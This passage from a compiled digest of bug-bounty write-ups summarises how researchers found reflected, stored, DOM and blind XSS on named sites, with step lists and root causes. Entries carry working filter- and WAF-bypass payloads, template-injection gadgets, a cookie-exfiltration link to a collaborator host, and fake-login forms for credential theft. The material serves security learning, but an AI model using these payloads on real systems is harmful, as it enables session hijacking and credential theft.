3. Intercept the request (Caido/Burp) and bypass the client filter by escaping the function name: `<script>al\u0065rt('hello')</script>`.
4. The server stores the payload and it executes on every browser/device visiting the page — stored XSS.
5. Report with the request that bypassed the client-side-only filter.
Root cause: XSS filtering ran only in the browser; the server accepted and stored raw markup, so a Unicode-escaped `alert` bypassed the client filter and executed for every visitor.

> Source: https://vikram1337.medium.com/how-i-hacked-nasa-74f4ada6e90c

---

## Two-Click Reflected XSS in the OroPlatform Demo CMS (First CVE)

**Target:** OroPlatform demo CMS

**Severity/Bounty:** CVE (published)

1. Pick a target with a demo instance and a public repository (OroPlatform) and stand up a local VM (Ubuntu 20.04) to test the same build.
2. Map the CMS admin/demo surfaces and test input points: search fields, ticket creation, registration links.
3. Inject a marker and find the reflected parameter — the value is rendered without encoding.
4. Build the two-click payload (victim must click a crafted link, then a button) that executes in the CMS origin.
5. Document version, request/response and impact, then submit as a CVE (oroplatform demo CMS).
Root cause: The CMS reflected user input into the page without encoding, so a crafted two-click link executed JavaScript in the application's origin.

> Source: https://medium.com/@zumiyumi/how-i-discovered-my-first-cve-7b1e2987326c

---

## Reflected XSS filter bypass on a redirect parameter

**Target:** Redacted main domain

**Severity/Bounty:** Not stated

1. Dork for parameterised paths: `site:target inurl:redirect`.
2. The open-redirect test fails, but the `redirect?t=` value is reflected inside a `<script>` block in the page source.
3. `alert('1')` is filtered; inspect what the filter strips (tags/script).
4. Bypass with `</script><svg/onload=alert(xss)>//` - closes the script block and executes the handler.
Root cause: The parameter is reflected into a script context and defended with a tag-based blocklist rather than context-aware encoding.

> Source: https://moustadif.medium.com/how-i-bypassed-reflected-xss-in-well-known-platform-274c07f97674

---

## AngularJS client-side template injection through the orderBy filter

**Target:** Bug bounty VDP (image bank)

**Severity/Bounty:** Not stated

1. Find an AngularJS-rendered page and test interpolation (`{{7*7}}`) in fields and URL parameters.
2. The image bank's sort parameter is passed straight into the `orderBy` filter, so `?sort={{7*7}}` evaluates to 49.
3. Angular 1.6 removed the expression sandbox, so `{{constructor.constructor('alert(document.domain)')()}}` in the same parameter executes JavaScript.
4. Escalate the execution to session/token theft or authenticated actions on the VDP's origin.
Root cause: User input is concatenated into an AngularJS expression evaluated by the orderBy filter, and the 1.6 sandbox removal means arbitrary JS runs instead of a data-only expression.

> Source: https://medium.com/@xJay/angularjs-client-side-template-injection-the-orderby-filter-20002ca2a0e8

---

## Three reflected XSS on Lululemon by abusing a quote-escaped script reflection

**Target:** Lululemon (Bugcrowd)

**Severity/Bounty:** Not stated

1. Parameter-brute the main domain; `q` is reflected inside a script block: `var q="omar";`.
2. Quotes are backslash-escaped (`addslashes`-style), so quote breakout fails - but you can close the script tag: `</script><script>alert(document.domain)</script>`.
3. Confirm the payload on the main site, then look for the same pattern on subdomains.
4. Collect endpoints with `gau` piped through `uro`, filter static assets, and append `?q=<url-encoded payload>` to every endpoint with `sed`.
5. Request them with `httpx -ms "<payload>"` to find reflections; three RXSS were confirmed.
Root cause: User input is reflected into a script context and defended only by quote escaping, so closing the script element still yields script execution.

> Source: https://omar0x01.medium.com/how-i-found-3-rxss-on-the-lululemon-bug-bounty-program-fa357a0154c2

---

## Polyglot XSS payload chain on a Bugcrowd program ($$$)

**Target:** Bugcrowd program (redacted)

**Severity/Bounty:** $$$

1. Build a context-agnostic polyglot starting from a tag-agnostic vector: `<K/contentEditable/autoFocus/OnFocus=(alert)(1)>`.
2. Add escapes for the common containers so it breaks out wherever it lands: `</Title/</Style/</Script/</textArea/</iFrame/`.
3. Add comment/quote escapes (`/ '/ '/ "/ "/ /*\`) so surrounding JavaScript comments do not swallow the payload.
4. Extend for CSP and DOM XSS: `\74k` octal encoding and `<Base/Href=//X55.is>` for script loading, plus CRLF/octal variants.
5. Fire the final payload across reflected and DOM sinks on the program's surfaces until one executes.
Root cause: A single unencoded reflection plus a filter that only blocks known tags/payloads; the polyglot defeats context-specific escaping instead of targeting one sink.

> Source: https://memmedrehimzade.medium.com/poliqlot-xss-payload-vasit%C9%99sil%C9%99-bug-bounty-946732c1ba98

---

## Stored XSS through the appointment colour value in a hospital dashboard

**Target:** Bug bounty program (hospital management SaaS)

**Severity/Bounty:** Not stated

1. Map the hospital dashboard and intercept every action; the appointment update request is `POST /hospital/2163/doctor/22/appointment/update` with `{"name":"My Appointment","color":"#FFFFFF"}`.
2. Change `color` to `#FFFFFF>"`; the server returns 200 OK.
3. The value is rendered unescaped wherever appointment colours are displayed (the doctor's dashboard), so the payload executes for staff viewing it.
4. Escalate from the dashboard to session/token theft or admin actions.
Root cause: The colour field is stored and rendered into the dashboard's HTML without encoding, so any field that ends up in markup is an XSS sink.

> Source: https://medium.com/@rdzsp/getting-paid-with-just-picking-color-bug-bounty-d3dbbac277fa

---

## XSS through the anonymous_id cookie parameter

**Target:** Private HackerOne program (land listing site)

**Severity/Bounty:** Not stated

1. Inspect the 404 page and the request's cookies; note `anonymous_id` among them.
2. The `anonymous_id` value is reflected on the page.
3. Inject by closing the script tag and adding the payload into the cookie value.
4. The script executes in the page context for the browser carrying that cookie.
Root cause: A cookie value is reflected into the page without encoding, so a cookie the attacker can influence becomes an XSS vector.

> Source: https://thilakesh0079.medium.com/cookie-parameter-to-xss-bounty-writeups-2-7bff96e798c9

---

## Stored XSS at Nvidia through AngularJS client-side template injection

**Target:** Nvidia (bug bounty)

**Severity/Bounty:** Not stated

1. Create a post as a normal user and capture the request.
2. Normal XSS payloads (`<svg/onload=confirm(1)>`) are printed as text.
3. Try template syntaxes (`{{2*10}}`, `${2*10}`, `#{2*10}`, `<%=2*10%>`); only `{{ }}` evaluates, identifying AngularJS.
4. Post `{{constructor.constructor('alert(1)')()}}` - it executes when the post is rendered, giving stored XSS.
Root cause: Post content is rendered inside an AngularJS scope that evaluates `{{ }}` expressions, so user input becomes executable template code.

> Source: https://xthemo.medium.com/stored-xss-at-nvidia-via-angular-js-template-injection-3c9793218860

---

## Self-XSS escalated to stored XSS ($1,200), plus CSRF and open redirect

**Target:** Private program (identity redacted)

**Severity/Bounty:** USD 1,200

1. Put an XSS payload in your profile name - it fires only in your own view (self-XSS, no value).
2. Find where the same field is rendered for other users (support/admin panel, team listing, exported report) - the payload now fires for them: stored XSS.
3. Separately capture the email-change request: no CSRF token, so an auto-submitting form changes the victim's email.
4. Also test the post-login redirect parameter for an external URL - it accepts one, giving open redirect.
5. Report the stored XSS as the paid finding and the other two as supporting issues.
Root cause: The profile field is stored and re-rendered without output encoding in other users' views; the related forms also lack CSRF tokens and redirect validation.

> Source: https://ahmadaabdulla.medium.com/mr-robot-self-xss-from-informative-to-high-1200-csrf-open-redirect-self-xss-to-stored-92f371ba3da1

---

## GitHub MathJax HTML-tag filter bypass in rendered Markdown ($10,000)

**Target:** GitHub (Markdown rendering / MathJax)

**Severity/Bounty:** USD 10,000

1. Note that GitHub renders `$$...$$` math in Markdown with MathJax, and look up known MathJax issues - versions below 2.7.4 have an XSS through the `\unicode{}` primitive.
2. Create a test repo and start with the canonical unicode-escape payload: `$$\u003cu\u003eHello\u003c/u\u003e{}$$` (and `\uffofu` variants) - GitHub's sanitizer strips it.
3. Iterate on the construction: the sanitizer filters HTML tags but the MathJax `\unicode{}` output is generated client-side, so encode the markup so it survives the filter and materialises after rendering.
4. Confirm script execution in the rendered file, then report; GitHub paid $10,000 for the bypass.
Root cause: GitHub filtered HTML tags in Markdown before handing the text to MathJax, but MathJax's `\unicode{}` renders encoded characters as markup afterwards, so the sanitizer and the renderer disagree about what the string means.

> Source: https://infosecwriteups.com/how-i-got-10-000-from-github-for-bypassing-filtration-of-html-tags-db31173c8b37

---

## Apple stored XSS through an unprotected profile Location field ($5,000)

**Target:** Apple (bug bounty)

**Severity/Bounty:** USD 5,000

1. After subdomain enumeration (12k hosts) and httprobe, pick a profile-bearing subdomain and make your profile public.
2. Name and bio reject XSS payloads with 403 (WAF), so test every other profile field - the `Location` field was unprotected.
3. Send plain HTML first; it is accepted but the request is HTML-encoded in the browser, so replay the intercepted request with the raw payload in Burp.
4. The HTML injection renders on the public profile; escalate to `<script>`/`onerror` payloads for stored XSS, then report.
Root cause: One profile field bypassed the WAF and output encoding that the other fields enforced, so attacker markup was stored and rendered on public profiles.

> Source: https://hamzadzworm.medium.com/5000-for-apple-stored-xss-and-another-blind-xss-still-under-review-e9f6f5a76eb1

---

## Stored XSS in an e-commerce review/profile field

**Target:** eCommerce bug bounty program (redacted)

**Severity/Bounty:** Not stated

1. Map every field that persists and is rendered back (reviews, profile, address, support tickets).
2. Submit a context-breaking payload: `"><img src=x onload=alert(document.cookie)>`.
3. Reload the page where the value is displayed (and any admin/staff view of it) - the script fires for whoever loads it.
4. Report with the storage location and the rendered context.
Root cause: The stored value is concatenated into an HTML attribute without encoding, so the quote breaks out and the injected handler executes.

> Source: https://medium.com/@raymond-lind/how-i-found-a-simple-stored-xss-9a6b1c5e0afa

---

## DOM XSS hidden behind a JSON body: turn the GET into a POST and put the payload in the key

**Target:** Keycloak-based app (nuclei keycloak-xss template)

**Severity/Bounty:** Not stated

1. Run the nuclei `keycloak-xss.yaml` template against Keycloak hosts found with subfinder/httpx; it flags a reflected XSS in the login flow.
2. The flagged request is a GET with parameters the app ignores; switch it to POST and set `Content-Type: application/json`.
3. Put the payload in a JSON key rather than a value: `{"<img onerror=confirm('XSS') src/>":1}` - the client-side code renders keys without encoding.
4. Send it, follow the response in the browser and confirm the alert fires in the target origin.
5. Report with the exact POST body and the DOM sink.
Root cause: The client-side renderer injects JSON keys into HTML without encoding, and the server accepts a JSON body on an endpoint normally reached by GET, so the payload survives to the DOM.

> Source: https://c0ff33b34n.medium.com/simple-dom-xss-trick-c9b29364477c

---

## Reflected XSS through a return_pathname parameter that first looked like an open redirect

**Target:** Bug bounty program (redacted)

**Severity/Bounty:** Not stated (rated high by the program)

1. Notice a `return_pathname=` parameter holding a URL-encoded path that exists on the site; treat any URL-carrying parameter as a candidate for traversal, SSRF, XSS and open redirect.
2. Confirm the open redirect: `?return_pathname=https%3a%2f%2fexample.com` - the value lands in `<a href="https://example.com">Back</a>` and clicking it leaves the site.
3. Try to break out of the href: `%22%20onload%3Dconfirm(1)`, `%26quot%3B%2Bonmouseover%3Dprompt(1)`, `%22%3E%3Cscript%3Ealert(1)%3C%2Fscript%3E` - all are filtered/encoded and fail.
4. Instead of breaking out, change the scheme: `?return_pathname=javascript%3aalert%281%29` - the response contains `<a href="javascript:alert(1)">`.
5. Click the Back button and the JavaScript executes in the site's origin - reflected XSS (click-triggered) from what was initially a low-value open redirect.
Root cause: The parameter is HTML-encoded into an href but its scheme is never validated, so `javascript:` URLs survive and execute when the link is clicked.

> Source: https://medium.com/@raymond-lind/finding-reflected-xss-in-a-strange-way-289a4f3fa630

---

## DOM XSS in a login redirect parameter ($775, Synack Quality Rule)

**Target:** Synack Red Team program (redacted.com)

**Severity/Bounty:** USD 775

1. Read the site's JavaScript bundles and look for `getParameterByName`-style helpers feeding a sink.
2. Trace the source: `window.location.href` -> `getParameterByName('target')`; the sink: `$window.location.href = vm.credentials.redirect || "/"` after a successful login.
3. Because the sink assigns to `location.href`, a `javascript:` scheme executes in the page origin.
4. Payload: `?target=javascript:alert(document.domain)` on the login page, then complete the login so the redirect branch runs.
5. The alert fires in the target origin - report as DOM XSS with the source/sink trace; paid $775 (QR 3/3).
Root cause: The redirect value is read from the query string and assigned directly to `location.href` without scheme validation, so a `javascript:` URI executes when the post-login redirect runs.

> Source: https://medium.com/@haroonhameed_76621/winning-qr-with-dom-based-xss-bug-bounty-poc-4b4048cf285d

---

## Reflected XSS through double URL encoding to bypass a WAF filter

**Target:** Bug bounty target (search input, redacted)

**Severity/Bounty:** Not stated

1. In a search box, a single quote is replaced with `hello1&` (and `'&` elsewhere) - the filter decodes and rewrites input once.
2. Single URL encoding is decoded before filtering, so `%27` still gets replaced; try double encoding instead: `%2527` -> the filter sees `%27`, the backend decodes again to `'`.
3. The plain `'><script>` payload still errors out, so switch to an attribute handler: `' onfocus='alert(1)` double-encoded as `%2527%2520onfocus%253D%2527alert%25281%2529%2527%2520`.
4. Click the search field and the alert fires; add `autofocus` to trigger it on page load: `%2527%2520onfocus%253D%2527alert%25281%2529%2527%2520autofocus%253D%2527`.
5. `' onmouseover='alert(1)` double-encoded works the same way.
Root cause: The WAF decodes and inspects the input only once while the application decodes again, so a double-encoded quote and handler reach the HTML attribute unescaped.

> Source: https://ag3n7.medium.com/got-another-xss-using-double-encoding-e6493a9f7368

---

## CVE-2022-40088: reflected XSS in Simple College Website via hex-escaped payloads

**Target:** Simple College Website 1.0 (SourceCodester) - /college_website/index.php?page=

**Severity/Bounty:** Not stated (CVE-2022-40088)

1. Send random text to `/college_website/index.php?page=<text>` and see it echoed unencoded into the HTML.
2. The output is capitalised, so normal JavaScript (`alert`, `script`) breaks - the app uppercases the input.
3. Use only characters unaffected by case plus hex escapes for every letter: `[]["\146\151\154\164\145\162"]["\143\157\156\163\164\162\165\143\164\157\162"]("\145\166\141\154\50...")()`.
4. The hex escapes decode inside the string literals after the case transformation, so `filter`/`constructor`/`eval(atob(...))` still resolve.
5. Trigger the URL and the code executes - assigned CVE-2022-40088.
Root cause: The `page` parameter is echoed without encoding, and the naive uppercase transformation is defeated because JavaScript hex escapes (`\146` for `f`) are case-insensitive to the transform.

> Source: https://gowthamaraj-rajendran.medium.com/how-i-found-cve-2022-40088-6e1ada4d37

---

## DOM XSS through a reversed, hex-encoded, card-cut returnTo parameter (Akamai WAF bypass)

**Target:** Private program (redacted) - /en-us/login.html?returnTo=

**Severity/Bounty:** Not stated

1. Revisit an old open-redirect report; the redirect is fixed, but the login flow now appends `?returnTo=<hex>` to the login URL.
2. Decoding the hex gives gibberish - the string is also reversed and cut in half (the second half is prepended to the first, like cutting a deck of cards).
3. Confirm by appending a run of `A`s to the post-auth URL: the encoded value contains `41` repeated - hex for `A` - proving the transform.
4. Reconstruct the encoding to craft arbitrary values: take `javascript:prompt(document.domain)`, apply the card cut, hex-encode, then reverse the hex string.
5. After login the value is sent to `/authcheck`, decoded back to the JavaScript URI and assigned to `window.location.href` - DOM XSS.
6. The non-obvious encoding also bypasses the Akamai WAF that blocks normal payloads.
Root cause: The returnTo value is decoded server-side and returned to a `location.href` sink without scheme validation, and the reversed/cut/hex transform hides the payload from the WAF.

> Source: https://bendtheory.medium.com/remediation-archeology-finding-and-decoding-an-ancient-xss-ea541c1106d1

---

## Blind XSS in an upload filename that fired in the admin panel five times

**Target:** Synack Red Team program (foreign-language fintech)

**Severity/Bounty:** Synack bounty (amount not stated)

1. Browse a foreign-language target with a translation extension - less-tested surface; map every API request in Burp.
2. Business-logic and IDOR attempts fail (cookie hash blocks ID changes); find a hidden document-upload form in the settings used for admin verification.
3. The upload is a JSON POST with `filename` and `data` (base64 of the file); the upload can be repeated until admins approve the document.
4. Put a blind XSS payload in the `filename` value and upload a valid document so the request is accepted.
5. Wait for the admin review panel to render the filename - the collector fires (five hits), confirming blind XSS in the staff console.
6. Report with the payload and the callback evidence (check the program allows third-party XSS hunters first).
Root cause: The uploaded filename is stored and rendered unescaped in the administrator's review interface, so a payload in the JSON `filename` field executes in the staff session.

> Source: https://infosecwriteups.com/russian-roulette-xss-bbba6afd2570

---

## Stored XSS by storing an SVG as a .jpeg thumbnail on a CDN

**Target:** Private HackerOne program (social platform, redacted)

**Severity/Bounty:** Not stated (medium severity)

1. Find a feature that fetches media from a user-supplied URL (here: a post media fetch); SSRF attempts return only Envoy metadata headers and are triaged as duplicate.
2. Test how the fetcher handles HTML pages: given a page URL it locates an image inside and stores it as a thumbnail.
3. Host an HTML page that references `evil.svg`; the SVG contains `<script>alert('x')</script>`.
4. The fetcher saves the SVG content as `image/svg+xml` but with a `.jpeg` extension on the CDN.
5. The stored file executes JavaScript when opened - stored XSS on the CDN origin (medium severity because it is a CDN host).
Root cause: The media fetcher derives the extension from the source file name while trusting the fetched content type, so SVG with embedded JavaScript is stored and served as an image.

> Source: https://medium.com/pentesternepal/interesting-stored-xss-via-meta-data-eb8fe1de8b33

---

## Stored XSS in a TikTok account display name (disclosed HackerOne report)

**Target:** TikTok (web) - account name rendered in another user's flow

**Severity/Bounty:** Not stated (HackerOne, disclosed)

1. Rename your TikTok account to a name carrying an XSS payload and then hunt for every place that name is rendered - profile, notifications, and the flow another user goes through when sending you a video.
2. In that send-video flow the account name is inserted into the page as HTML.
3. A `<script>` tag does not execute (the renderer strips/ignores script elements), so switch to an event-handler payload inside an element: `<img src=x onerror=alert(1)>`.
4. The popup fires when the victim opens the send-video screen - stored XSS from an account name, no victim action beyond using the feature.
5. Report with the exact render location; the finding was disclosed only after the fix.
Root cause: A user-controlled display name is concatenated into HTML in another user's UI without encoding, and the naive script-tag filter is bypassed with an inline event handler.

> Source: https://aidilarf.medium.com/stored-xss-at-https-www-tiktok-com-11fed6db0590

---

## Reflected XSS on an error page where the parameter is reflected inside a script tag

**Target:** Bug bounty target (error page, redacted)

**Severity/Bounty:** Bounty paid (amount not stated)

1. Find an old error page through web.archive.org (the live site no longer shows it); the URL has a `result` parameter that appears to do nothing visible.
2. View source: the `result` value is reflected inside a `<script>` block, not in HTML text.
3. Test the context: sending `paste_"> _` produces no popup - you cannot inject markup while inside the script body without closing it.
4. Close the script element first and open a new one: `</script><img src=x onerror=alert(1)>` (URL-encoded as `%3C/script%3E%3Cimg%20src=x%20onerror=alert(1)%3E`).
5. The alert fires - reflected XSS; reported 11/10, triaged in 1 day, paid within a week.
Root cause: The error page interpolates the `result` parameter directly into a script block, so a `</script>` sequence terminates the block and lets new HTML/JS be injected.

> Source: https://infosecwriteups.com/my-latest-xss-finding-explained-to-beginners-bug-bounty-8674fa3626e7

---

## League of Legends easyXDM XSS: bypassing referrer and origin allowlists (2016)

**Target:** account.leagueoflegends.com (Riot Games)

**Severity/Bounty:** Not stated (responsible disclosure)

1. Review the easyXDM producer at `account.leagueoflegends.com/pm.html`; it exports `send` (arbitrary cross-origin AJAX), `get-cookies` and `set-cookies`.
2. Two defences exist: a `document.referrer` check against an allowlist (leagueoflegends.com, riotgames.com, lolesports.com, pvp.net, ...) and an origin check on every cross-origin message.
3. Bypass the referrer check with a JavaScript-based open redirect on an allowlisted host: easyXDM's `FrameElementTransport` redirects the top window when `document.referrer` does not match `xdm_e`, so loading `remotetransport.html?xdm_e=https://attacker&xdm_p=5` yields a redirect on the allowlisted origin.
4. Chain it through another consumer on an allowlisted host (`apollo.na.leagueoflegends.com/apollo/cors/index.html`) to load `pm.html` with an attacker referrer.
5. Bypass the origin check with `HashTransport`: data is passed from a child iframe to the parent via `location.hash`, and the parent cannot tell who changed the hash - so the message origin is spoofable.
6. With both checks bypassed, the attacker page calls `get-cookies` and `send` on the producer, reading Riot cookies and making authenticated requests.
Root cause: easyXDM's referrer/origin checks are enforced by the transport layer rather than by the page, and two transport implementations (FrameElementTransport redirect and HashTransport hash passing) let an attacker forge both the referrer and the message origin.

> Source: https://medium.com/@bored.engineer/xss-on-account-leagueoflegends-com-via-easyxdm-2016-75bcf9d582b5

---

## CVE-2022-42710: stored XSS in Linear eMerge E3 by uploading an XML payload with a .jpg extension

**Target:** Linear eMerge E3 access-control/building-management system

**Severity/Bounty:** Not stated (CVE-2022-42710)

1. Source-review the PHP: `badge_template_print.php` takes a `tpl` parameter and passes it to `simplexml_load_file(TPL_DIR . $template, 'SimpleXMLElement', LIBXML_NOENT)`.
2. There is no LIBXML_NOENT in this build, so classic XXE is out - but the parser still parses any file that contains well-formed XML regardless of extension.
3. Read the rest of the script: whatever sits inside the `<background>` tag is echoed into the page, so a crafted template yields XSS.
4. Build the template: an `<orientations>` root with `<orientation>` and `<background>` children, and put the payload inside `<![CDATA[ <script>alert(document.domain)</script> ]]>` so the parser treats it as text while the browser executes it.
5. Find the upload handler `person_funct.php`: it limits size, renames the file to a timestamp and forces a `.jpg` extension - none of which matters, because `simplexml_load_file()` only cares about the file's syntax.
6. Upload the XML as `exploit.jpg` (stored at `/user_img/20220830152741.jpg`), then request `badge_template_print.php?tpl=../user_img/20220830152741.jpg`.
7. The echoed background tag fires the script - stored XSS from a "JPG" upload.
Root cause: The uploader validates only the extension while the template renderer parses any file as XML and echoes the background tag unencoded, so an image-extension upload becomes an XML template that delivers stored XSS.

> Source: https://omar0x01.medium.com/cve-2022-42710-a-journey-through-xxe-to-stored-xss-851d74dfe917

---

## DOM-XSS in Swagger UI used to render a fake login and steal credentials

**Target:** Public program: api.redirect.com (Swagger UI 3.14.1-3.37.0)

**Severity/Bounty:** Not stated

1. Subdomain-enumerate a public program and fingerprint the hosts; Wappalyzer flags `api.redirect.com` as Swagger UI.
2. Swagger UI versions 3.14.1-3.37.0 render the spec fetched from the `url` query parameter, and spec fields (title/description/parameter descriptions) are inserted as HTML.
3. Host the malicious spec yourself. Minimal YAML with a payload in `info.description`:
   `swagger: '2.0'` / `info: {title: X, description: "<form><math><mtext></form><form><mglyph><svg><mtext><textarea><path id=\"</textarea><img onerror=alert(document.cookie) src=1>\">"}` / `paths: {}`.
4. Open `https://api.redirect.com/swagger-ui/?url=https://attacker/test.yaml` - the description renders and the onerror fires (DOM-XSS).
5. Escalate from alert to impact: replace the payload with a full-width HTML form that posts credentials to your server, styled to look like the real login. The victim sees the genuine Swagger host in the address bar.
6. Report the reflected DOM-XSS plus the credential-theft PoC.
Root cause: Swagger UI fetches an attacker-controlled spec via the `url` parameter and renders its description fields as HTML, so any visitor can be shown attacker markup on the target's own origin.

> Source: https://medium.com/@M0X0101/how-i-was-able-to-steal-users-credentials-via-swagger-ui-dom-xss-e84255eb8c96

---

## XSS in a translation feature found by Intruder fuzzing, paid $200 in crypto

**Target:** Crypto exchange bug bounty (single in-scope domain)

**Severity/Bounty:** USD 200

1. Revisit the target after a couple of weeks: new features mean new bugs. Capture the new translation widget's request in Burp.
2. Manual payloads are sanitised - the value is escaped in the response - so stop guessing and fuzz: send the request to Intruder with an XSS payload list.
3. After the attack, sort results by response length: a few payloads are noticeably longer than the rest.
4. Review those responses ("show response") - the payload survived only for a specific context. The working one was a polyglot: `javascript:/--><details/open/ontoggle='+/`/+/"/+/onmouseover=1/+/[ /[]/+alert(/@PortSwiggerRes/)//'>`.
5. Submit with the polyglot and the response showing execution; triaged and paid $200.
Root cause: The translation endpoint escapes common payloads but the parameter is still reflected into an attribute context where a polyglot breaks out, so only a context-aware payload executes.

> Source: https://kingcoolvikas.medium.com/how-i-found-my-first-xss-on-a-bug-bounty-program-c41107617ce1

---

## Stored XSS in Microsoft Booking: `javas cript:` scheme bypass plus a CSP bypass via script-src-elem

**Target:** Microsoft 365 Booking (MSRC)

**Severity/Bounty:** Not stated (MSRC case)

1. Microsoft Booking has an internal booking page and a public service page. Create a booking and look at the free-text notes/message field.
2. Plain XSS payloads fail, but the field allows links/tags. Test an anchor with a scheme payload: `<a href=\"javascript:alert(1)\">XSS</a>` is filtered.
3. Break the keyword: `<a href=\"javas cript:alert(document.domain)\">XSS</a>` is accepted and fires when the recipient clicks the link.
4. The first payload returns `cookies undefined` - a CSP blocks inline execution. Inspect the CSP and note `script-src-elem` is used.
5. Overwrite the policy through the same injection: append `&token=;script-src-elem 'unsafe-inline'` to the href so the injected fragment rewrites the directive and permits inline script.
6. Final payload exfiltrates the session: `<a href=\"javas cript:document.location='https://collaborator/?c='+document.cookie\"&token=;script-src-elem%20%27unsafe-inline%27>Click</a>`.
7. A victim (or support agent) clicking the booking link sends their cookies to the Collaborator - stored XSS with session theft.
Root cause: The rich-text field accepts a scheme with an embedded space (`javas cript:`) and a second parameter that rewrites the page's `script-src-elem` CSP directive, so both the scheme filter and the CSP are bypassed.

> Source: https://mtechghost.medium.com/stored-xss-vulnerability-in-microsoft-booking-e593de3344e0

---

## Apple account takeover via blind XSS planted in a Google Maps place name and surfaced through Apple Maps

**Target:** Apple community subdomain (iCloud login)

**Severity/Bounty:** Not stated (Apple)

1. Enumerate Apple subdomains at scale (about 20k live hosts) and look for the community subdomain that authenticates with an iCloud account - a takeover there means iCloud-account takeover.
2. The profile has a Location field that is filled automatically from Apple Maps. Apple Maps accepts `maps.apple.com/?q=<name>&address=<address>` and forwards to Google Maps.
3. Create a place in Google Maps that does not exist in the index, put a blind-XSS payload in the place name, and share it via the `maps.apple.com` endpoint.
4. Attach that map as your profile location: the place name is rendered by the Apple community site.
5. Open the profile in a second account (or wait for any visitor): the blind payload fires and the XSS-Hunter collector receives the visitor's cookies.
6. Replay the cookies - the victim's account (and its iCloud-linked session on that subdomain) is taken over.
Root cause: The community profile renders a location name sourced from an external map provider without encoding, so attacker-controlled map place names become stored XSS on the Apple origin.

> Source: https://hamzadzworm.medium.com/how-i-got-a-bug-that-leads-to-takeover-accounts-of-any-user-who-view-my-profile-913c8704f6cd

---

## VueJS reflected XSS via client-side template injection in an email parameter

**Target:** VueJS application (redacted)

**Severity/Bounty:** Not stated

1. Fingerprint the app first - a VueJS front end changes the payload set entirely. The vulnerable parameter was `?email=`, and every HTML tag was filtered.
2. Tags are irrelevant for client-side template injection: the value is compiled by Vue's template engine, so `{{ }}` expressions execute. Working probes:
   `{{_Vue.h.constructor \`alert(1)\`()}}` and `{{$emit.constructor \`alert(1)\`()}}`.
3. Build a real PoC with the constructor gadget, e.g. `{{_Vue.h.constructor('x','console.log(\"hi\")')()}}`.
4. For impact, replace the body and URL: `{{$emit.constructor \`history.replaceState(null,null,'../../../login'); document.body.innerHTML = \"<h1>Please login to continue</h1><form>Username: <input type='text'>Password: <input type='password'></form>\"\`()}}`.
5. The page is rewritten into a credential-phishing form under the real origin, with the address bar pointing at the target's `/login` path.
6. Report the CSTI payload plus the phishing PoC (no tags needed, so HTML filters are useless).
Root cause: The parameter is interpolated into a Vue template and compiled client-side, so template expressions in user input are evaluated as JavaScript even when all HTML tags are filtered.

> Source: https://medium.com/@sid0krypt/vue-js-reflected-xss-fae04c9872d2

---

## Blind XSS in an email-merge request field, confirmed via Burp Collaborator mailbox, paid $1000

**Target:** Private PHP program - email-merge request feature

**Severity/Bounty:** USD 1000 (rated critical)

1. The program pays only for high/critical, so go hunting for stored/blind XSS rather than low-hanging issues. Directory-brute force finds `/admin` (200) - an admin dashboard, but nothing directly exploitable.
2. Note the admin panel is only prone to username enumeration; shift focus to features that send data to staff: here, an "Email-Merge request" that requires admin approval.
3. Check whether an arbitrary address is accepted: `"@xyz.com` returns account-not-found, so the field is validated - but not against quotes.
4. Use Burp Collaborator as a disposable mailbox. Payload in the local part, wrapped so it lands in the rendered email:
   `"><script src=https://xyz.xss.ht>"@subdomain.burpcollaborator.net`
5. Sign up with that address, click the verification link received on the Collaborator, then submit the merge request.
6. When an admin opens the merge request, XSS Hunter fires and returns the page DOM, the admin's IP and cookies - the cookies were not HttpOnly.
7. Replay the cookies with EditThisCookie, land in the admin dashboard with all customers' merge requests, and report (critical, $1000).
Root cause: The email address is embedded into the admin-facing merge-request email without encoding, so an address containing HTML/script executes in the admin's session, and session cookies lack HttpOnly.

> Source: https://yaseenzubair.medium.com/blind-xss-in-email-field-1000-bounty-b19b25a23236

---

## Hacking the hackers: self-XSS that fired in a recruiter's data-import tool, and a blind XSS that owned a phishing kit's admin panel

**Target:** LinkedIn (blind self-XSS, $1000) + Telegram scam bot + bank-phishing kit

**Severity/Bounty:** USD 1000 (LinkedIn); maximum payout on the phishing-kit program

1. Self-XSS can still pay when the payload is stored and rendered by *other* systems: put a blind-XSS probe in a public profile field (LinkedIn "skills") and wait. A year later a recruiter tool that imported candidate data rendered the stored value and fired the probe, dumping a list of security-industry profiles with names, addresses and phone numbers.
2. Identify the owner of the third-party system from the referer/domain in the XSS Hunter hit, disclose responsibly, and $1000 follows - the bug is in the importer, not in the profile.
3. Second story: scam bots message you on Telegram/Instagram. Reply with a blind-XSS payload instead of engaging; when the operator opens the conversation in their bot panel, the probe fires and returns the panel's DOM and the service's database structure.
4. Third story: a bank-smishing SMS pointed at a credential-harvesting site. Submit a blind-XSS payload in the *password* field of the fake login form (no validation there) - the kit's operator panel renders it, giving you the panel, the victim list and the stolen card/CVV data.
5. Report the kit to the impersonated bank (and to the hosting provider); the bank's program paid its maximum for the intelligence and the takedown lead.
6. The pattern: stored/blind XSS is valuable wherever an attacker or a third-party tool later views the value - profile fields, support tickets, and the scammer's own admin panel.
Root cause: User-controlled profile/form fields are stored without encoding and later rendered in third-party tools and admin panels, so a self-XSS becomes a blind XSS that executes in someone else's privileged context.

> Source: https://krevetk0.medium.com/hacking-hackers-for-fun-and-profit-784e6c7897e8

---

## DOM XSS in an unauthenticated region-selector parameter that reached window.open

**Target:** Synack Red Team program (redacted.com)

**Severity/Bounty:** USD 775 (QR 3/3 quality rule)

1. No subdomain enumeration on this program - read the main domain's JavaScript bundles instead. Two files (`AuthService.js`, `TeamworkApi.js`-style) hold the routing logic.
2. Find `saveRegion(regionId, forceReload)`: it POSTs to `/Unauthenticated/SaveRegion`, sets a `RegionId` cookie, then reads `getParameterByName('url')` and calls `window.open(url, '_self')` after a 1s timeout.
3. `getParameterByName` only does `decodeURIComponent` - no scheme check - so the `url` parameter flows straight into a navigation sink.
4. As an unauthenticated visitor, open `https://redacted.com/?url=javascript:alert(document.domain)` and pick a region (Save Region).
5. The modal closes, the timeout fires, `window.open('javascript:...','_self')` executes in the site origin - DOM XSS with no login required.
6. Escalate the PoC to `javascript:alert(document.cookie)` and report with the source->sink trace (paid $775 under Synack's quality rule).
Root cause: A query-string value is decoded and passed to `window.open(url,'_self')` without validating its scheme, so `javascript:` URLs execute in the application origin.

> Source: https://medium.com/@haroonhameed_76621/dom-based-xss-for-fun-and-profit-bug-bounty-poc-f4b9554e95d

---

## XSS on an admin login page without authentication, found by fuzzing an undocumented parameter

**Target:** Open-source PHP application (redacted.redacted.com/admin/login)

